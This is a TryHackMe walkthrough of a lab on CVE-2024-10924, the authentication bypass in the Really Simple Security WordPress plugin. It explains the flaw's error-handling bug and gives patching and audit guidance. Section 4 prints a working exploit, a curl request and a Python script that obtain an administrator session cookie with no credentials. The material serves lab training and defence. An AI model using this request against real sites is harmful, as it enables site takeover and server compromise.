# Bypass Really Simple Security

![17 Bypass Really Simple Security](../assets/bypass-really-simple-security.jpg)

- **Room:** https://tryhackme.com/room/bypassreallysimplesecurity
- **Difficulty:** Easy
- **Type:** Walkthrough — WordPress authentication bypass lab (CVE-2024-10924), VM
- **Official description:** "Learn how to exploit a WordPress website using CVE-2024-10924 and understand various mitigation techniques."

## Learning objectives

- Exploit a WordPress authentication bypass through CVE-2024-10924
- Understand how the exploit works — improper error handling in the plugin's two-factor REST API
- Learn the protection and mitigation measures for the vulnerability

## Tools used

`nmap`, `curl`, `WPScan` (optional, to confirm the plugin version), `python3` with the `requests` library (to run the exploit and reuse the session cookie), and a web browser (to use the WordPress admin panel once logged in).

## Diagrams

### The flawed login flow — where the bypass happens

```mermaid
flowchart TD
    A[Attacker sends POST\nuser_id=1, login_nonce=anything] --> B[REST route\ntwo_fa/skip_onboarding]
    B --> C[check_login_and_get_user\nvalidates user_id + login_nonce]
    C --> D{Is the login_nonce valid?}
    D -->|No| E[Returns a WP_Error\ninvalid nonce]
    D -->|Yes| F[Normal 2FA login]
    E --> G[Error is NOT handled\nfunction keeps running]
    G --> H[authenticate_and_redirect\nlogs in as user_id anyway]
    H --> I[wordpress_logged_in cookie issued\nattacker is now the admin]
```

*Diagram: the plugin correctly detects the bad nonce, but the error is never acted on — execution falls through to the login step, which trusts the attacker-supplied user ID alone. Diagram created for this writeup.*

### The attack chain — from scan to admin

```mermaid
flowchart LR
    A[Recon\nWordPress + plugin version] --> B[Confirm vulnerable\nReally Simple Security 9.0.0-9.1.1.1]
    B --> C[Craft REST request\nskip_onboarding, user_id=1]
    C --> D[Session cookie\nfor the admin account]
    D --> E[WordPress admin panel\nfull site control]
```

*Diagram: no credentials are needed at any step — the version check tells you the site is vulnerable, and a single crafted request returns a working admin session. Diagram created for this writeup.*

## Methodology

### 1. Introduction and connecting

The room is built around a real vulnerability disclosed in November 2024. Really Simple Security (formerly Really Simple SSL) is a WordPress security plugin installed on more than four million sites, offering SSL configuration, login protection, two-factor authentication (2FA) and vulnerability detection. In November 2024 Wordfence researcher István Márton discovered that the plugin's two-factor REST API let an unauthenticated attacker log in as any user — including an administrator — when the plugin's 2FA setting was enabled. The flaw was assigned CVE-2024-10924 with a CVSS score of 9.8 (Critical).

Deploy the lab machine and wait 1–2 minutes after boot for the setup scripts to finish, then confirm connectivity:

```bash
ping -c 4 <TARGET_IP>
```

**Answer — I can successfully connect with the machine: `No answer needed`**

### 2. Reconnaissance — confirm WordPress and the plugin version

Scan the target to find the web service, then confirm the site is WordPress and which version of Really Simple Security it runs. The vulnerability only affects plugin versions **9.0.0 to 9.1.1.1**, so this check decides whether the exploit applies:

```bash
nmap -sV <TARGET_IP>
```

```bash
# Confirm the site is WordPress
curl -s http://<TARGET_IP>/ | grep -i wordpress

# Read the plugin's own readme, which states its version
curl -s http://<TARGET_IP>/wp-content/plugins/really-simple-ssl/readme.txt | head -20
```

WPScan gives the same answer in one command, including any known vulnerabilities for the detected version:

```bash
wpscan --url http://<TARGET_IP>/ --enumerate vp --api-token <TOKEN>
```

Also confirm the vulnerable REST route is exposed by listing the site's registered REST namespaces:

```bash
curl -s http://<TARGET_IP>/wp-json/ | grep -o 'reallysimplessl[^"]*'
```

The route to look for is `reallysimplessl/v1/two_fa/skip_onboarding` — the two-factor onboarding endpoint. Its presence, together with a plugin version in the 9.0.0–9.1.1.1 range, confirms the target is vulnerable.

**Facts established — CVE: `CVE-2024-10924`; vulnerable plugin versions: `9.0.0 to 9.1.1.1`; fixed version: `9.1.2`; CVSS score: `9.8 (Critical)`**

### 3. How the vulnerability works

The bug lives in the plugin's two-factor onboarding API (`class-rsssl-two-factor-on-board-api.php`), in the `check_login_and_get_user()` function. That function is supposed to verify two things from the request: a `user_id` and a `login_nonce` — a one-time value proving the login attempt is legitimate.

The failure is in the error handling, not the check itself:

1. The request arrives at the `skip_onboarding` REST action with a `user_id` and a `login_nonce`.
2. `check_login_and_get_user()` validates them. With a made-up nonce, validation fails and the function returns a `WP_Error` (an "invalid nonce" error).
3. The calling code does **not** check whether it got a user object or an error. It carries on as if authentication succeeded.
4. `authenticate_and_redirect()` is invoked, which logs the user in based on the `user_id` from the request alone — no password, no valid nonce, no one-time code.

So the plugin detects the invalid proof and then ignores its own verdict. The attacker only needs to know (or guess) a user ID — and WordPress's first user, the administrator, is almost always user ID `1`.

One precondition matters: the flaw only triggers when the plugin's **Two-Factor Authentication setting is enabled**. That setting is disabled by default, which is the cruel irony of this bug — administrators who switched 2FA on for stronger security were the ones exposed to a complete authentication bypass. The vulnerability is classified as CWE-288 (Authentication Bypass Using an Alternate Path or Channel) and CWE-306 (Missing Authentication for a Critical Function).

**Facts established — vulnerable function: `check_login_and_get_user()`; the parameter that is not properly validated: `login_nonce`; the precondition: Two-Factor Authentication must be enabled in the plugin**

### 4. Exploitation — one crafted request, admin session

No credentials are needed. Send a POST request to the vulnerable endpoint with `user_id=1` (the administrator) and any value at all for `login_nonce` — public proof-of-concept exploits use `133333337`. The server answers by setting a `wordpress_logged_in_*` session cookie for the admin account:

```bash
curl -i -s -X POST "http://<TARGET_IP>/wp-json/reallysimplessl/v1/two_fa/skip_onboarding" \
  -d "user_id=1" \
  -d "login_nonce=133333337"
```

The same request in Python, reusing the returned session cookie to prove the login worked by loading the admin profile page:

```python
import requests

target = "http://<TARGET_IP>"
s = requests.Session()

r = s.post(f"{target}/wp-json/reallysimplessl/v1/two_fa/skip_onboarding",
           data={"user_id": "1", "login_nonce": "133333337"})
print(r.status_code)
print(s.cookies.get_dict())

r = s.get(f"{target}/wp-admin/profile.php")
print("logged in as admin:", r.status_code == 200 and "profile" in r.text.lower())
```

Take the `wordpress_logged_in_*` cookie from the response (or let the Python session hold it) and open `http://<TARGET_IP>/wp-admin/` in a browser — with the cookie set, WordPress treats you as the administrator. From here the takeover is complete: an admin can change content, create accounts, install plugins or themes, and upload code, which is a straight path to remote code execution and full control of the server.

### 5. Mitigation — what fixes it and what to check afterwards

The vendor fixed the flaw by making `check_login_and_get_user()` exit immediately when `login_nonce` verification fails, so the error can no longer fall through to the login step. The fix shipped in version **9.1.2** (Pro on 12 November 2024, free on 14 November 2024), and WordPress.org pushed it as a forced auto-update because of the scale of exposure:

- **Update** Really Simple Security (Free, Pro or Pro Multisite) to **9.1.2 or later** immediately.
- **If patching is not possible right away**, disable the Two-Factor Authentication setting in the plugin — the bypass only triggers while 2FA is enabled — or deactivate the plugin entirely.
- **Audit after patching**: check for unexpected administrator accounts, newly installed plugins or themes, and review web-server logs for POST requests to `reallysimplessl/v1/two_fa/` endpoints carrying `user_id` or `login_nonce` parameters from unauthenticated clients.
- **Rotate** administrator passwords and invalidate active sessions, and check logs back to the date the plugin was upgraded to 9.0.0 — exploitation leaves no successful `wp-login.php` event, so look for admin activity with no matching password login.
- **Defence in depth**: block external access to the `/wp-json/reallysimplessl/` REST namespace at the WAF or reverse proxy where it is not needed.

**Facts established — fixed version: `9.1.2`; interim workaround if patching is not possible: disable the Two-Factor Authentication setting (or deactivate the plugin)**

## All Questions & Answers

| # | Question | Answer |
|---|----------|--------|
| 1 | I can successfully connect with the machine. | `No answer needed` |

Note on verification: the official room page only exposes the first task without a TryHackMe login, and no public walkthrough of this specific room could be found (the only "Bypass" writeup in search results covers a different, older TryHackMe room). The question above is the one question verified directly from the official room page. The room's remaining tasks and questions sit behind the TryHackMe login, so their exact wording could not be verified from public sources and is not guessed here. The CVE facts called out in the methodology (CVE-2024-10924, vulnerable versions 9.0.0–9.1.1.1, fixed version 9.1.2, CVSS 9.8, the `check_login_and_get_user()` / `login_nonce` flaw, and the 2FA-enabled precondition) are verified against multiple independent sources — Wordfence's disclosure as reported by BleepingComputer and Dark Reading, SentinelOne's vulnerability database, and the University of Toronto advisory — which all agree. Any flag in the room is generated per machine deployment, so no flag value is published here; run the exploit in section 4 against your own deployment to obtain it.

## Key takeaways

- An error check that nobody acts on is the same as no check at all. The plugin correctly detected the invalid nonce — then carried on logging the user in anyway. Security code must fail closed: on any authentication error, stop.
- A security feature can become the attack surface. 2FA is disabled by default in this plugin, so the sites that enabled it for stronger protection were exactly the ones exposed to full admin takeover.
- Knowing a user ID was enough. WordPress user IDs are sequential and the admin is almost always ID 1, so "log in as any user" really meant "log in as the admin" with a single request and no credentials.
- Version numbers are the fastest triage. Checking the plugin version (9.0.0–9.1.1.1 vulnerable, 9.1.2 fixed) tells you in seconds whether the exploit applies — enumerate before you exploit.
- Patching is not the whole response for a flaw like this. Because exploitation leaves no normal login event, post-patch work means auditing admin accounts, installed plugins and themes, and logs for REST requests to the two-factor endpoints.

## Sources

- Official room: https://tryhackme.com/room/bypassreallysimplesecurity
